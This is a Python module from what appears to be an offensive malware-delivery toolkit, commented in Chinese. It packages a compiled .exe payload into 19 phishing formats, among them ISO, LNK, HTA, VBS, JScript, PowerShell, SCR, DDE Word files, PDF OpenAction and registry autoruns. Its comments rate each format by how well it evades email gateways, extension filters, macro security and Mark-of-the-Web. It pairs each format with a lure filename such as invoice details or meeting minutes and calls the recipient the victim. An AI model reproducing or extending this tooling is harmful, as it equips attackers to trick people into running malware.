# -*- coding: utf-8 -*-
"""特殊投递文件生成器（Delivery Artifact Generator；1.0.7 拆为 delivery 包）。"""
import base64
import os
import random
import shutil
import struct
import time
import zipfile

from .. import lnk as _lnk
from .common import *  # noqa: F401,F403
from .common import _ICO_CACHE  # noqa: F401
from .common import (_tag, _safe_display, _write, _b64wrap, _Node, _both16, _both32, _rec_time,
                    _dir_rec, _pt_rec, _mangle, _joliet, _collect, _layout, _dir_children,
                    _iso_dir_size, _joliet_dir_size, _pad, _pvd)  # noqa: F401
from .iso import build_iso, _gen_iso
from .docs import (_gen_docm, _gen_pdf, _gen_url, _gen_scf, _gen_img, _gen_zip, _gen_lnk)
from .scripts import (_gen_scr, _gen_hta, _vbs_decoder, _gen_vbs, _gen_wsf, _JS_DECODER,
                      _gen_js, _gen_jse, _gen_vbe, _gen_htm, _gen_bat, _gen_ps1, _gen_reg)

__all__ = ["KINDS", "deliver", "build_iso"]


# ------------------------------------------------------------------ 元信息 --
KINDS = {
    # ---- 容器型：一个文件自带载荷，目标只需双击/解压 ----
    "iso":   "光盘镜像（Win10/11 双击挂载，内含隐藏载荷 + 诱饵目录）",
    "img":   "磁盘镜像（同 iso，.img 扩展名，绕过只拦 .iso 的网关）",
    "zip":   "压缩包（内含 lnk + 隐藏载荷 + 诱饵目录，任何 Windows 都能用）",
    # ---- 解释器型：系统自带宿主直接执行 ----
    "hta":   "HTML Application（mshta.exe 解释，伪装成网页/帮助文件）",
    "htm":   "HTML 网页（IE/内嵌浏览器打开即触发 ActiveX）",
    "vbs":   "VBScript（wscript 执行，内嵌 base64 载荷）",
    "vbe":   "VBScript 编码版（扩展名绕过只查 .vbs 的过滤）",
    "wsf":   "Windows Script File（XML 分节，可承载更大载荷）",
    "js":    "JScript（wscript 执行，内嵌 base64 载荷）",
    "jse":   "JScript 编码版（扩展名绕过只查 .js 的过滤）",
    "bat":   "批处理（cmd 执行，certutil 解码落盘）",
    "ps1":   "PowerShell 脚本（FromBase64String 落盘后隐藏启动）",
    # ---- 直接可执行型 ----
    "scr":   "屏保程序（exe 改扩展名，双击执行）",
    "lnk":   "快捷方式（指向载荷/UNC，体积最小，不触发 MOTW）",
    # ---- 文档 / 外壳型 ----
    "docm":  "Word 文档 + DDE 字段（打开即触发，绕过宏安全设置）",
    "pdf":   "PDF + OpenAction JavaScript",
    "url":   "Internet 快捷方式（指向 UNC / 本地路径）",
    "scf":   "Shell Command File（资源管理器直接执行）",
    "reg":   "注册表文件（导入即写启动项，指向 UNC/本地载荷）",
}

# 控制台分组展示用：group -> [(kind, 短标题, 一句话说明), ...]
GROUPS = [
    ("容器型 · 一个文件自带载荷", [
        ("iso", "光盘镜像 .iso", "最稳 · Win10/11 双击挂载，绕过邮件网关与 MOTW"),
        ("img", "磁盘镜像 .img", "同 iso · 网关只拦 .iso 时换这个"),
        ("zip", "压缩包 .zip", "最通用 · 解压后点根目录 lnk，不依赖 Win10"),
    ]),
    ("解释器型 · 系统自带宿主", [
        ("hta", "网页应用 .hta", "最快 · mshta 直接跑，体积小"),
        ("vbs", "脚本 .vbs", "过邮件过滤 · wscript 执行"),
        ("js",  "脚本 .js", "同上 · JScript 引擎"),
        ("vbe", "脚本 .vbe", "同 vbs · 扩展名绕过只查 .vbs 的规则"),
        ("jse", "脚本 .jse", "同 js · 扩展名绕过只查 .js 的规则"),
        ("wsf", "脚本 .wsf", "XML 分节 · 可载更大载荷"),
        ("bat", "批处理 .bat", "cmd 执行 · certutil 解码，无需脚本宿主"),
        ("ps1", "PowerShell .ps1", "FromBase64String 落盘 · 需右键运行或策略放行"),
        ("htm", "网页 .htm", "IE/内嵌浏览器打开触发 · 老环境兜底"),
    ]),
    ("直接可执行 / 外壳型", [
        ("scr", "屏保 .scr", "exe 改扩展名 · 双击必然执行"),
        ("lnk", "快捷方式 .lnk", "体积最小 · 不触发 MOTW"),
        ("docm", "Word .docm", "DDE 字段 · 打开提示更新链接"),
        ("pdf", "PDF .pdf", "OpenAction JavaScript"),
        ("url", "网址 .url", "Internet 快捷方式 · 指向 UNC"),
        ("scf", "外壳 .scf", "Explorer 直接执行"),
        ("reg", "注册表 .reg", "导入即写启动项 · 落地用"),
    ]),
]



# ------------------------------------------------------------------ 总入口 --
_GEN = {
    # 容器型
    "iso": _gen_iso,
    "img": _gen_img,
    "zip": _gen_zip,
    # 解释器型
    "hta": _gen_hta,
    "htm": _gen_htm,
    "vbs": _gen_vbs,
    "vbe": _gen_vbe,
    "wsf": _gen_wsf,
    "js": _gen_js,
    "jse": _gen_jse,
    "bat": _gen_bat,
    "ps1": _gen_ps1,
    # 直接可执行 / 外壳
    "scr": _gen_scr,
    "lnk": _gen_lnk,
    "docm": _gen_docm,
    "pdf": _gen_pdf,
    "url": _gen_url,
    "scf": _gen_scf,
    "reg": _gen_reg,
}

# 默认显示名池：不同形态配不同「看起来该打开」的名字
_DEFAULT_NAME = {
    "iso": "项目资料归档",
    "img": "设备备份镜像",
    "zip": "资料汇总",
    "hta": "报销单明细",
    "htm": "通知公告",
    "vbs": "系统配置脚本",
    "vbe": "配置校验脚本",
    "wsf": "数据导出工具",
    "js": "脚本工具",
    "jse": "数据校验",
    "bat": "一键修复",
    "ps1": "环境检测",
    "scr": "屏幕保护程序",
    "lnk": "打开文件夹",
    "docm": "会议纪要-待确认",
    "pdf": "发票明细",
    "url": "共享资料入口",
    "scf": "打开文件夹",
    "reg": "显示设置修复",
}


def deliver(exe_path, out_dir, kind="hta", name=None, **kw):
    """生成一种投递形态。

    exe_path  已编译好的载荷（.exe，C# 轨或 PyInstaller 轨都行）
    out_dir   输出目录
    kind      KINDS 里的键
    name      受害者看到的显示名（不含扩展名），不给则从默认池取
    kw        额外参数：vol/decoy（iso）、unc（url）、cmd（docm）、title（hta）
    """
    kind = (kind or "hta").lower()
    if kind not in _GEN:
        raise ValueError("不支持的投递形态 %s，可选: %s"
                         % (kind, ", ".join(sorted(_GEN))))
    if not os.path.exists(exe_path):
        raise IOError("载荷不存在: %s" % exe_path)
    out_dir = os.path.abspath(out_dir)
    os.makedirs(out_dir, exist_ok=True)
    display = name or (_DEFAULT_NAME.get(kind, "文档") + "_" + _tag(4))
    # display 会被 20 个生成器直接拼进输出路径（os.path.join(out_dir,
    # display + ".hta")）。name 来自控制台表单，填 `../../../etc/cron.d/x`
    # 就能把投递文件写到 out_dir 之外。这里在唯一入口收敛：
    # 去分隔符、去 ..、去首尾点、限长。
    display = _safe_display(display)
    res = _GEN[kind](exe_path, out_dir, display, **kw)
    res.update({
        "kind": kind,
        "display": display,
        "size": os.path.getsize(res["artifact"]),
        "payload_size": os.path.getsize(exe_path),
    })
    return res
